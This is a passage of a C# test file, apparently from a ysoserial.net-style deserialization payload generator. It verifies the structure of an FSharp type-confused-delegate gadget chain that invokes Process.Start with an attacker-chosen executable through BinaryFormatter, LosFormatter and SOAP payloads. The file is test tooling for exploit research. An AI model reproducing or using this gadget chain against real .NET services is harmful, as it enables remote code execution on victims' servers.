        }

        private static void AssertTcdFSharpSoapGraph(string wire,
            string executable, string arguments, string cell)
        {
            var document = new System.Xml.XmlDocument();
            document.PreserveWhitespace = true;
            document.LoadXml(wire);

            string structural = TcdFSharpSoapCanonicalStructuralText(
                TcdFSharpSoapStructuralText(document));
            foreach (string expected in new[]
            {
                TcdFSharpTargetIdentity,
                "System.Core, Version=3.5.0.0",
                "mscorlib, Version=2.0.0.0",
                TcdFSharpFromFunctions,
                TcdFSharpFromConverter,
                TcdFSharpAdapt,
                TcdFSharpInvoke,
                TcdFSharpBinaryDynamic,
                "System.Collections.Generic.HashSet`1",
                "System.Collections.Generic.List`1",
            })
            {
                AssertTrue(structural.IndexOf(
                        TcdFSharpSoapCanonicalStructuralText(expected),
                        StringComparison.Ordinal) >= 0,
                    cell + " contains exact structural SOAP token " + expected);
            }
            foreach (string forbidden in new[]
            {
                TcdFSharpToolIdentity,
                "FromFunctions@33",
                "FromConverter@3146",
                "Adapt@3034",
                "Version=4.0.0.0",
                "System.Workflow",
                "PowerShell",
                "TypeConfuseDelegateFSharpGenerator",
                "YsonetSoapAlias",
                "Ysonet.TypeConfuseDelegateFSharp.Soap",
                "SoapRootProxy",
                "SoapComparerProxy",
                "SoapHashSetProxy",
                "SoapFromFunctionsProxy",
                "SoapHashFunctionProxy",
                "SoapAdaptProxy",
                "SoapLookupFunctionProxy",
                "SoapInvokeProxy",
                "SoapBinaryDynamicProxy",
                "SoapSortedLookupProxy",
                "SoapListProxy",
                "SoapDelegateEntryProxy",
                "SoapDelegateProxy",
                "SoapMethodInfoProxy",
            })
            {
                AssertTrue(structural.IndexOf(
                        TcdFSharpSoapCanonicalStructuralText(forbidden),
                    StringComparison.Ordinal) < 0,
                    cell + " contains no generation/runtime-only SOAP type or namespace "
                        + forbidden);
            }
            AssertTrue(structural.IndexOf(TcdFSharpSoapCanonicalStructuralText(
                    typeof(TypeConfuseDelegateFSharpGenerator).Assembly.FullName),
                    StringComparison.Ordinal) < 0,
                cell + " contains no authoring-assembly type namespace");

            System.Xml.XmlElement root = TcdFSharpSoapOnlyType(document,
                "System.Collections.Generic.HashSet`1", cell + " root");
            if (root == null) return;
            AssertTcdFSharpSoapMemberOrder(root,
                new[] { "Version", "Comparer", "Capacity", "Elements" },
                cell + " HashSet");
            AssertEqual("2", TcdFSharpSoapMemberValue(document, root, "Version"),
                cell + " HashSet Version");
            AssertEqual("3", TcdFSharpSoapMemberValue(document, root, "Capacity"),
                cell + " HashSet Capacity");

            string[] elements = TcdFSharpSoapMemberStrings(document, root, "Elements");
            AssertEqual(2, elements.Length,
                cell + " keeps two HashSet Elements even when their text is equal");
            if (elements.Length == 2)
            {
                AssertEqual(executable, elements[0],
                    cell + " writes the executable as HashSet element zero");
                AssertEqual(arguments, elements[1],
                    cell + " writes arguments as HashSet element one");
            }

            System.Xml.XmlElement comparer = TcdFSharpSoapResolveMember(
                document, root, "Comparer");
            AssertTrue(comparer != null && TcdFSharpSoapDecodedName(comparer)
                    .StartsWith(TcdFSharpFromFunctions, StringComparison.Ordinal),
                cell + " root references the sole FromFunctions comparer");
            AssertEqual(1, TcdFSharpSoapTypeCount(document,
                TcdFSharpFromFunctions),
                cell + " contains exactly one FromFunctions comparer record");
            if (comparer == null) return;

            System.Xml.XmlElement hash = TcdFSharpSoapResolveMember(
                document, comparer, "hash");
            System.Xml.XmlElement adapt = TcdFSharpSoapResolveMember(
                document, comparer, "eq");
            AssertTrue(hash != null && TcdFSharpSoapDecodedName(hash)
                    .StartsWith(TcdFSharpFromConverter, StringComparison.Ordinal),
                cell + " comparer restores the FromConverter hash function");
            AssertTrue(adapt != null && TcdFSharpSoapDecodedName(adapt)
                    .StartsWith(TcdFSharpAdapt, StringComparison.Ordinal),
                cell + " comparer restores Adapt equality");
            if (adapt == null) return;

            System.Xml.XmlElement lookup = TcdFSharpSoapResolveMember(
                document, adapt, "f");
            System.Xml.XmlElement lookupHolder = lookup == null ? null
                : TcdFSharpSoapResolveMember(document, lookup, "f");
            AssertTrue(lookupHolder != null
                && TcdFSharpSoapDecodedName(lookupHolder)
                    .StartsWith("DelegateSerializationHolder",
                        StringComparison.Ordinal),
                cell + " Adapt reaches the outer confused delegate holder");
            if (lookupHolder == null) return;
            AssertTcdFSharpSoapMemberOrder(lookupHolder,
                new[] { "Delegate", "method0", "method1" },
                cell + " lookup holder");

            System.Xml.XmlElement attacker = TcdFSharpSoapResolveMember(
                document, lookupHolder, "Delegate");
            System.Xml.XmlElement benign = attacker == null ? null
                : TcdFSharpSoapResolveMember(document, attacker, "delegateEntry");
            AssertEqual("get_Item", TcdFSharpSoapMemberValue(
                document, attacker, "methodName"),
                cell + " physical delegate head is SortedList.get_Item");
            AssertEqual("UnaryDynamicImpl", TcdFSharpSoapMemberValue(
                document, benign, "methodName"),
                cell + " linked delegate entry is the benign FSharp method");
            AssertTrue(benign != null && TcdFSharpSoapResolveMember(
                    document, benign, "delegateEntry") == null,
                cell + " lookup delegate has exactly two linked entries");
            AssertTrue(TcdFSharpSoapMemberValue(document, lookupHolder, "method0")
                    .IndexOf("get_Item", StringComparison.Ordinal) >= 0
                && TcdFSharpSoapMemberValue(document, lookupHolder, "method1")
                    .IndexOf("UnaryDynamicImpl", StringComparison.Ordinal) >= 0,
                cell + " holder method0/method1 preserve attacker/benign order");

            System.Xml.XmlElement sorted = attacker == null ? null
                : TcdFSharpSoapResolveMember(document, attacker, "target");
            AssertTrue(sorted != null
                && TcdFSharpSoapDecodedName(sorted) == "SortedList"
                && sorted.NamespaceURI.EndsWith("/System.Collections",
                    StringComparison.Ordinal),
                cell + " lookup target is the non-generic System.Collections.SortedList");
            if (sorted == null) return;
            AssertTcdFSharpSoapMemberOrder(sorted, new[]
            {
                "keys", "values", "_size", "version", "comparer",
                "keyList", "valueList",
            }, cell + " SortedList");
            AssertEqual("1", TcdFSharpSoapMemberValue(document, sorted, "_size"),
                cell + " SortedList contains exactly one entry");
            string[] keys = TcdFSharpSoapMemberStrings(document, sorted, "keys");
            AssertTrue(keys.Length == 1 && keys[0] == executable,
                cell + " SortedList's one lookup key is the executable");

            System.Xml.XmlElement values = TcdFSharpSoapResolveMember(
                document, sorted, "values");
            System.Xml.XmlElement inner = TcdFSharpSoapArrayItem(
                document, values, 0);
            AssertTrue(values != null && TcdFSharpSoapArrayCount(values) == 1
                && inner != null && TcdFSharpSoapDecodedName(inner)
                    .StartsWith(TcdFSharpInvoke, StringComparison.Ordinal),
                cell + " SortedList's one value is Invoke@3000");
            if (inner == null) return;
            AssertEqual(executable, TcdFSharpSoapMemberValue(document, inner, "t"),
                cell + " Invoke@3000 closes its t field over the executable");

            System.Xml.XmlElement binaryDynamic = TcdFSharpSoapResolveMember(
                document, inner, "f");
            AssertTrue(binaryDynamic != null && TcdFSharpSoapDecodedName(binaryDynamic)
                    .StartsWith(TcdFSharpBinaryDynamic, StringComparison.Ordinal),
                cell + " Invoke@3000 wraps BinaryDynamicImpl@5136");
            System.Xml.XmlElement start = binaryDynamic == null ? null
                : TcdFSharpSoapResolveMember(document, binaryDynamic, "minfo");
            AssertEqual("Start", TcdFSharpSoapMemberValue(document, start, "Name"),
                cell + " BinaryDynamic minfo method name");
            AssertEqual("System.Diagnostics.Process",
                TcdFSharpSoapMemberValue(document, start, "ClassName"),
                cell + " BinaryDynamic minfo declaring type");
            AssertEqual("System.Diagnostics.Process Start(System.String, System.String)",
                TcdFSharpSoapMemberValue(document, start, "Signature"),
                cell + " BinaryDynamic minfo pins Process.Start(string,string)");

            AssertEqual(2, TcdFSharpSoapTypeCount(document,
                TcdFSharpFromConverter),
                cell + " contains only the hash and lookup FromConverter records");
            AssertEqual(1, TcdFSharpSoapTypeCount(document, TcdFSharpAdapt),
                cell + " contains one Adapt record");
            AssertEqual(1, TcdFSharpSoapTypeCount(document, TcdFSharpInvoke),
                cell + " contains one Invoke record");
            AssertEqual(1, TcdFSharpSoapTypeCount(document,
                TcdFSharpBinaryDynamic),
                cell + " contains one BinaryDynamic record");
        }

        private static System.Xml.XmlElement TcdFSharpSoapOnlyType(
            System.Xml.XmlDocument document, string prefix, string message)
        {
            System.Xml.XmlElement found = null;
            int count = 0;
            foreach (System.Xml.XmlNode node in document.GetElementsByTagName("*"))
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element == null || !TcdFSharpSoapDecodedName(element)
                    .StartsWith(prefix, StringComparison.Ordinal)) continue;
                found = element;
                count++;
            }
            AssertEqual(1, count, message + " has one exact target type record");
            return found;
        }

        private static int TcdFSharpSoapTypeCount(
            System.Xml.XmlDocument document, string prefix)
        {
            int count = 0;
            foreach (System.Xml.XmlNode node in document.GetElementsByTagName("*"))
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element != null && TcdFSharpSoapDecodedName(element)
                    .StartsWith(prefix, StringComparison.Ordinal)) count++;
            }
            return count;
        }

        private static string TcdFSharpSoapDecodedName(
            System.Xml.XmlElement element)
        {
            return element == null ? ""
                : System.Xml.XmlConvert.DecodeName(element.LocalName);
        }

        private static string TcdFSharpSoapStructuralText(
            System.Xml.XmlDocument document)
        {
            var text = new StringBuilder();
            foreach (System.Xml.XmlNode node in document.GetElementsByTagName("*"))
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element == null) continue;
                text.Append(TcdFSharpSoapDecodedName(element)).Append('\n');
                text.Append(Uri.UnescapeDataString(element.NamespaceURI)).Append('\n');
                foreach (System.Xml.XmlAttribute attribute in element.Attributes)
                {
                    if (attribute.NamespaceURI ==
                        "http://www.w3.org/2000/xmlns/")
                    {
                        text.Append(Uri.UnescapeDataString(attribute.Value))
                            .Append('\n');
                    }
                }
            }
            return text.ToString();
        }

        private static string TcdFSharpSoapCanonicalStructuralText(string value)
        {
            // XmlMinifier URI-decodes SOAP CLR namespaces and removes the optional
            // whitespace after assembly-identity commas. Compare only structural
            // metadata, but canonicalize that harmless formatter spelling difference.
            return Uri.UnescapeDataString(value ?? "").Replace(", ", ",");
        }

        private static void AssertTcdFSharpSoapMemberOrder(
            System.Xml.XmlElement record, string[] expected, string message)
        {
            var actual = new List<string>();
            foreach (System.Xml.XmlNode node in record.ChildNodes)
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element != null) actual.Add(TcdFSharpSoapDecodedName(element));
            }
            AssertEqual(expected.Length, actual.Count,
                message + " writes the exact member count");
            for (int i = 0; i < expected.Length && i < actual.Count; i++)
                AssertEqual(expected[i], actual[i],
                    message + " member order at " + i);
        }

        private static System.Xml.XmlElement TcdFSharpSoapMember(
            System.Xml.XmlElement record, string memberName)
        {
            if (record == null) return null;
            foreach (System.Xml.XmlNode node in record.ChildNodes)
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element != null && TcdFSharpSoapDecodedName(element) == memberName)
                    return element;
            }
            return null;
        }

        private static System.Xml.XmlElement TcdFSharpSoapResolveMember(
            System.Xml.XmlDocument document, System.Xml.XmlElement record,
            string memberName)
        {
            return TcdFSharpSoapResolve(document,
                TcdFSharpSoapMember(record, memberName));
        }

        private static System.Xml.XmlElement TcdFSharpSoapResolve(
            System.Xml.XmlDocument document, System.Xml.XmlElement reference)
        {
            if (reference == null) return null;
            string href = reference.GetAttribute("href");
            if (String.IsNullOrEmpty(href))
                return reference.GetAttribute("null",
                    "http://www.w3.org/2001/XMLSchema-instance") == "1"
                    ? null : reference;
            string id = href[0] == '#' ? href.Substring(1) : href;
            foreach (System.Xml.XmlNode node in document.GetElementsByTagName("*"))
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element != null && element.GetAttribute("id") == id)
                    return element;
            }
            return null;
        }

        private static string TcdFSharpSoapMemberValue(
            System.Xml.XmlDocument document, System.Xml.XmlElement record,
            string memberName)
        {
            System.Xml.XmlElement value = TcdFSharpSoapResolveMember(
                document, record, memberName);
            return value == null ? null : value.InnerText;
        }

        private static int TcdFSharpSoapArrayCount(System.Xml.XmlElement array)
        {
            if (array == null) return 0;
            int count = 0;
            foreach (System.Xml.XmlNode node in array.ChildNodes)
                if (node is System.Xml.XmlElement) count++;
            return count;
        }

        private static System.Xml.XmlElement TcdFSharpSoapArrayItem(
            System.Xml.XmlDocument document, System.Xml.XmlElement array, int index)
        {
            if (array == null || index < 0) return null;
            int current = 0;
            foreach (System.Xml.XmlNode node in array.ChildNodes)
            {
                System.Xml.XmlElement element = node as System.Xml.XmlElement;
                if (element == null) continue;
                if (current++ == index) return TcdFSharpSoapResolve(document, element);
            }
            return null;
        }

        private static string[] TcdFSharpSoapMemberStrings(
            System.Xml.XmlDocument document, System.Xml.XmlElement record,
            string memberName)
        {
            System.Xml.XmlElement array = TcdFSharpSoapResolveMember(
                document, record, memberName);
            var values = new List<string>();
            int count = TcdFSharpSoapArrayCount(array);
            for (int i = 0; i < count; i++)
            {
                System.Xml.XmlElement value = TcdFSharpSoapArrayItem(
                    document, array, i);
                values.Add(value == null ? null : value.InnerText);
            }
            return values.ToArray();
        }

        private static void AssertTcdFSharpWireIdentities(byte[] binary, string cell)
        {
            foreach (string expected in new[]
            {
                TcdFSharpTargetIdentity,
                TcdFSharpFromFunctions,
                TcdFSharpFromConverter,
                TcdFSharpAdapt,
                "System.Collections.Generic.List`1",
                "IndexOf",
                "System.Collections.Generic.SortedList`2",
                "get_Item",
                "System.Diagnostics.Process Start(System.String, System.String)",
                "System.Collections.Generic.Dictionary`2",
                "hash",
                "eq",
                "keys",
                "values",
                "Comparer",
                "KeyValuePairs",
            })
            {
                AssertTrue(IndexOfUtf8(binary, expected) >= 0,
                    cell + " contains exact wire token " + expected);
            }

            foreach (string forbidden in new[]
            {
                TcdFSharpToolIdentity,
                "FromFunctions@33",
                "FromConverter@3146",
                "Adapt@3034",
                "Version=4.0.0.0",
                "System.Core",
                "System.Workflow",
                "PowerShell",
                "RuntimeMethodInfo",
                "TypeConfuseDelegateFSharpGenerator",
                "HashFunction",
                "StringBoolFunction",
                "LookupFunction",
                "SortedLookup",
                "DictionaryMarshal",
                "LegacyDelegateProxy",
                "LegacyMethodInfoProxy",
            })
            {
                AssertTrue(IndexOfUtf8(binary, forbidden) < 0,
                    cell + " contains no generation/runtime-only token " + forbidden);
            }
        }

        private static void AssertTcdFSharpGraph(TcdFSharpDictionaryCapture root,
            string executable, string arguments, string cell)
        {
            AssertTcdFSharpDictionaryPair(root, executable, arguments, cell);
            AssertEqual(2, root.Version, cell + " Dictionary Version is explicit");
            AssertEqual(3, root.HashSize, cell + " Dictionary HashSize is explicit");
            string[] expectedMemberOrder =
                { "Version", "Comparer", "HashSize", "KeyValuePairs" };
            AssertEqual(expectedMemberOrder.Length, root.MemberOrder.Length,
                cell + " Dictionary writes exactly four SerializationInfo members");
            for (int i = 0; i < expectedMemberOrder.Length
                && i < root.MemberOrder.Length; i++)
            {
                AssertEqual(expectedMemberOrder[i], root.MemberOrder[i],
                    cell + " Dictionary SerializationInfo member order at " + i);
            }

            TcdFSharpComparerCapture comparer = root.Comparer
                as TcdFSharpComparerCapture;
            AssertTrue(comparer != null, cell + " Dictionary carries the FSharp comparer");
            if (comparer == null) return;
            AssertEqual(1, TcdFSharpComparerCapture.InstanceCount,
                cell + " graph contains exactly one FromFunctions comparer instance");
            AssertTrue(Object.ReferenceEquals(root.Comparer,
                TcdFSharpComparerCapture.OnlyInstance),
                cell + " Dictionary comparer reference targets that sole instance");

            TcdFSharpRecord hash = comparer.Member("hash") as TcdFSharpRecord;
            TcdFSharpRecord adapt = comparer.Member("eq") as TcdFSharpRecord;
            AssertTrue(hash != null && adapt != null,
                cell + " comparer restores exact hash and eq members");
            if (hash == null || adapt == null) return;

            TcdFSharpRecord hashHolder = hash.Member("f") as TcdFSharpRecord;
            AssertTcdFSharpDelegateEntry(hashHolder, "IndexOf",
                "System.Collections.Generic.List`1", cell + " constant hash delegate");
            TcdFSharpRecord hashEntry = hashHolder == null
                ? null : hashHolder.Member("Delegate") as TcdFSharpRecord;
            IList hashTarget = hashEntry == null
                ? null : hashEntry.Member("target") as IList;
            AssertTrue(hashTarget != null && hashTarget.Count == 0,
                cell + " constant hash delegate targets an empty List<string>");
            TcdFSharpRecord hashMethod = hashHolder == null
                ? null : hashHolder.Member("method0") as TcdFSharpRecord;
            AssertEqual("Int32 IndexOf(System.String)",
                hashMethod == null ? null : hashMethod.Member("Signature"),
                cell + " constant hash uses List<string>.IndexOf");

            TcdFSharpRecord lookupFunction = adapt.Member("f") as TcdFSharpRecord;
            TcdFSharpRecord lookupHolder = lookupFunction == null
                ? null : lookupFunction.Member("f") as TcdFSharpRecord;
            AssertTcdFSharpDelegateEntry(lookupHolder, "get_Item",
                "System.Collections.Generic.SortedList`2",
                cell + " curried lookup delegate");
            TcdFSharpRecord lookupEntry = lookupHolder == null
                ? null : lookupHolder.Member("Delegate") as TcdFSharpRecord;
            TcdFSharpRecord sorted = lookupEntry == null
                ? null : lookupEntry.Member("target") as TcdFSharpRecord;
            AssertTrue(sorted != null, cell + " lookup target is the restored SortedList");
            if (sorted == null) return;

            string[] keys = sorted.Member("keys") as string[];
            object[] values = sorted.Member("values") as object[];
            IComparer<string> sortedComparer = sorted.Member("comparer")
                as IComparer<string>;
            AssertTrue(sortedComparer != null
                && sortedComparer.Compare("a", "a\u00ad") != 0,
                cell + " SortedList restores an ordinal, culture-independent comparer");
            int expectedCount = string.Equals(executable, arguments,
                StringComparison.Ordinal) ? 1 : 2;
            AssertTrue(keys != null && values != null
                && keys.Length == expectedCount && values.Length == expectedCount,
                cell + " SortedList carries one value per distinct trigger string");
            if (keys == null || values == null || values.Length == 0) return;
            for (int i = 1; i < keys.Length; i++)
                AssertTrue(StringComparer.Ordinal.Compare(keys[i - 1], keys[i]) < 0,
                    cell + " SortedList keys are serialized in ordinal order");
            for (int i = 1; i < values.Length; i++)
                AssertTrue(Object.ReferenceEquals(values[0], values[i]),
                    cell + " SortedList entries share the same inner FSharp function");

            TcdFSharpRecord inner = values[0] as TcdFSharpRecord;
            TcdFSharpRecord innerHolder = inner == null
                ? null : inner.Member("f") as TcdFSharpRecord;
            AssertTrue(innerHolder != null,
                cell + " the shared inner function carries its delegate holder");
            if (innerHolder == null) return;

            TcdFSharpRecord attacker = innerHolder.Member("Delegate")
                as TcdFSharpRecord;
            TcdFSharpRecord benign = attacker == null
                ? null : attacker.Member("delegateEntry") as TcdFSharpRecord;
            AssertTrue(attacker != null && benign != null,
                cell + " the confused delegate contains exactly two linked entries");
            if (attacker == null || benign == null) return;
            AssertTrue(attacker.Member("delegateEntry") == benign
                && benign.Member("delegateEntry") == null,
                cell + " the confused delegate chain terminates after two entries");
            AssertTrue(((string)attacker.Member("type")).StartsWith(
                "System.Converter`2", StringComparison.Ordinal),
                cell + " attacker delegate has one runtime argument");
            AssertTrue(((string)attacker.Member("type")).Contains(
                "System.Diagnostics.Process"),
                cell + " attacker return type is Process");
            AssertEqual("Start", attacker.Member("methodName"),
                cell + " attacker entry names Process.Start");
            AssertEqual("target0", attacker.Member("target"),
                cell + " attacker entry binds its first argument by holder member name");
            AssertEqual(executable, innerHolder.Member("target0"),
                cell + " the holder stores the executable as the closed first argument");
            AssertEqual("IsNullOrEmpty", benign.Member("methodName"),
                cell + " the remaining one-argument delegate is benign");

            TcdFSharpRecord startMethod = innerHolder.Member("method0")
                as TcdFSharpRecord;
            AssertEqual("System.Diagnostics.Process Start(System.String, System.String)",
                startMethod == null ? null : startMethod.Member("Signature"),
                cell + " the method holder pins Process.Start(string,string)");
        }

        private static void AssertTcdFSharpDelegateEntry(TcdFSharpRecord holder,
            string method, string targetTypePrefix, string message)
        {
            TcdFSharpRecord entry = holder == null
                ? null : holder.Member("Delegate") as TcdFSharpRecord;
            AssertTrue(entry != null, message + " is present");
            if (entry == null) return;
            AssertEqual(method, entry.Member("methodName"), message + " method name");
            string targetType = entry.Member("targetTypeName") as string;
            AssertTrue(targetType != null && targetType.StartsWith(targetTypePrefix,
                StringComparison.Ordinal), message + " target type");
            AssertTrue(entry.Member("delegateEntry") == null,
                message + " is a single-entry delegate");
        }

        private static void AssertTcdFSharpDictionaryPair(
            TcdFSharpDictionaryCapture root, string executable, string arguments,
            string message)
        {
            AssertTrue(root != null, message + " has a direct Dictionary root");
            if (root == null) return;
            AssertTrue(root.Pairs != null && root.Pairs.Length == 2,
                message + " carries exactly two Dictionary pairs");
            if (root.Pairs == null || root.Pairs.Length != 2) return;
            AssertEqual(executable, root.Pairs[0].Key,
                message + " writes the executable as pair zero");
            AssertEqual(arguments, root.Pairs[1].Key,
                message + " writes the argument string as pair one");
        }

        private static RunResult GenerateTcdFSharp(string formatter, bool minify,
            string command, bool rawCommand, bool test)
        {
            return RunTcdFSharpRequest(formatter,
                TcdFSharpInput(command, rawCommand, minify, test));
        }

        private static RunResult RunTcdFSharpRequest(string formatter, InputArgs args)
        {
            return PayloadRunner.GenerateGadget(new GenerationRequest
            {
                GadgetName = TcdFSharpGadget,
                FormatterName = formatter,
                OutputFormat = "",
                InputArgs = args,
            });
        }

        private static InputArgs TcdFSharpInput(string command, bool rawCommand,
            bool minify, bool test)
        {
            InputArgs args = new InputArgs();
            args.Cmd = command;
            args.IsRawCmd = rawCommand;
            args.Minify = minify;
            args.Test = test;
            return args;
        }

        private static byte[] TcdFSharpBinaryGraph(string formatter, object raw)
        {
            byte[] bytes = Bytes(raw);
            if (formatter.Equals(Formatters.BinaryFormatter,
                StringComparison.OrdinalIgnoreCase)) return bytes;
            if (!formatter.Equals(Formatters.LosFormatter,
                StringComparison.OrdinalIgnoreCase))
                throw new ArgumentException("No FSharp graph extractor for " + formatter + ".");

            byte[] envelope = Convert.FromBase64String(Encoding.UTF8.GetString(bytes));
            if (envelope.Length < 5 || envelope[0] != 0xff
                || envelope[1] != 0x01 || envelope[2] != 0x32)
                throw new Exception("LosFormatter payload has an unexpected object envelope.");
            int offset = 3;
            int length = ReadTcdFSharp7BitInt(envelope, ref offset);
            if (length < 0 || offset + length != envelope.Length)
                throw new Exception("LosFormatter payload has an invalid embedded BF length.");
            byte[] binary = new byte[length];
            Array.Copy(envelope, offset, binary, 0, length);
            return binary;
        }

        private static int ReadTcdFSharp7BitInt(byte[] bytes, ref int offset)
        {
            int value = 0;
            int shift = 0;
            for (int i = 0; i < 5; i++)
            {
                if (offset >= bytes.Length)
                    throw new Exception("Truncated LosFormatter length.");
                byte current = bytes[offset++];
                value |= (current & 0x7f) << shift;
                if ((current & 0x80) == 0) return value;
                shift += 7;
            }
            throw new Exception("Overlong LosFormatter length.");
        }

        private static int IndexOfUtf8(byte[] bytes, string value)
        {
            byte[] needle = Encoding.UTF8.GetBytes(value);
            for (int i = 0; i <= bytes.Length - needle.Length; i++)
            {
                int j = 0;
                while (j < needle.Length && bytes[i + j] == needle[j]) j++;
                if (j == needle.Length) return i;
            }
            return -1;
        }

        private static TcdFSharpDictionaryCapture CaptureTcdFSharpGraph(byte[] binary)
        {
            TcdFSharpComparerCapture.Reset();
            using (MemoryStream stream = new MemoryStream(binary))
            {
                var formatter = new System.Runtime.Serialization.Formatters.Binary.BinaryFormatter();
                formatter.Binder = new TcdFSharpCaptureBinder();
                return formatter.Deserialize(stream) as TcdFSharpDictionaryCapture;
            }
        }

        private sealed class TcdFSharpCaptureBinder : SerializationBinder
        {
            public override Type BindToType(string assemblyName, string typeName)
            {
                if (typeName.StartsWith(TcdFSharpFromFunctions,
                    StringComparison.Ordinal))
                    return typeof(TcdFSharpComparerCapture);
                if (typeName.StartsWith(TcdFSharpFromConverter,
                    StringComparison.Ordinal)
                    || typeName.StartsWith(TcdFSharpAdapt, StringComparison.Ordinal))
                    return typeof(TcdFSharpRecord);
                if (typeName.StartsWith("System.Collections.Generic.Dictionary`2",
                    StringComparison.Ordinal))
                    return typeof(TcdFSharpDictionaryCapture);
                if (typeName.StartsWith("System.Collections.Generic.SortedList`2",
                    StringComparison.Ordinal))
                    return typeof(TcdFSharpRecord);
                if (typeName.Equals("System.DelegateSerializationHolder",
                    StringComparison.Ordinal)
                    || typeName.Equals(
                        "System.DelegateSerializationHolder+DelegateEntry",
                        StringComparison.Ordinal)
                    || typeName.Equals(
                        "System.Reflection.MemberInfoSerializationHolder",
                        StringComparison.Ordinal))
                    return typeof(TcdFSharpRecord);
                if (typeName.EndsWith("[]", StringComparison.Ordinal)
                    && (typeName.Contains(TcdFSharpFromConverter)
                        || typeName.Contains("Microsoft.FSharp.Core.FSharpFunc`2")))
                    return typeof(object[]);
                if (assemblyName.IndexOf("FSharp.Core", StringComparison.Ordinal) >= 0
                    || typeName.IndexOf("TypeConfuseDelegateFSharp",
                        StringComparison.Ordinal) >= 0)
                {
                    throw new SerializationException(
                        "Unexpected FSharp graph type in capture: " + typeName + ", "
                            + assemblyName + ".");
                }
                return Type.GetType(typeName + ", " + assemblyName, true);
            }
        }

        [Serializable]
        private class TcdFSharpRecord : ISerializable
        {
            private readonly Dictionary<string, object> members =
                new Dictionary<string, object>(StringComparer.Ordinal);

            protected TcdFSharpRecord(SerializationInfo info, StreamingContext context)
            {
                SerializationInfoEnumerator values = info.GetEnumerator();
                while (values.MoveNext()) members[values.Name] = values.Value;
            }

            public object Member(string name)
            {
                object value;
                return members.TryGetValue(name, out value) ? value : null;
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException("FSharp captures are deserialization-only.");
            }
        }

        [Serializable]
        private sealed class TcdFSharpComparerCapture : TcdFSharpRecord,
            IEqualityComparer<string>
        {
            internal static int InstanceCount;
            internal static TcdFSharpComparerCapture OnlyInstance;

            private TcdFSharpComparerCapture(SerializationInfo info,
                StreamingContext context) : base(info, context)
            {
                InstanceCount++;
                if (InstanceCount == 1) OnlyInstance = this;
            }

            internal static void Reset()
            {
                InstanceCount = 0;
                OnlyInstance = null;
            }

            public bool Equals(string left, string right) { return false; }
            public int GetHashCode(string value) { return -1; }
        }

        [Serializable]
        private sealed class TcdFSharpDictionaryCapture : ISerializable
        {
            internal readonly int Version;
            internal readonly int HashSize;
            internal readonly IEqualityComparer<string> Comparer;
            internal readonly KeyValuePair<string, string>[] Pairs;
            internal readonly string[] MemberOrder;

            private TcdFSharpDictionaryCapture(SerializationInfo info,
                StreamingContext context)
            {
                var order = new List<string>();
                SerializationInfoEnumerator members = info.GetEnumerator();
                while (members.MoveNext()) order.Add(members.Name);
                MemberOrder = order.ToArray();
                Version = info.GetInt32("Version");
                HashSize = info.GetInt32("HashSize");
                Comparer = (IEqualityComparer<string>)info.GetValue(
                    "Comparer", typeof(IEqualityComparer<string>));
                Pairs = (KeyValuePair<string, string>[])info.GetValue(
                    "KeyValuePairs", typeof(KeyValuePair<string, string>[]));
            }

            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                throw new NotSupportedException("FSharp captures are deserialization-only.");
            }
        }
    }
}
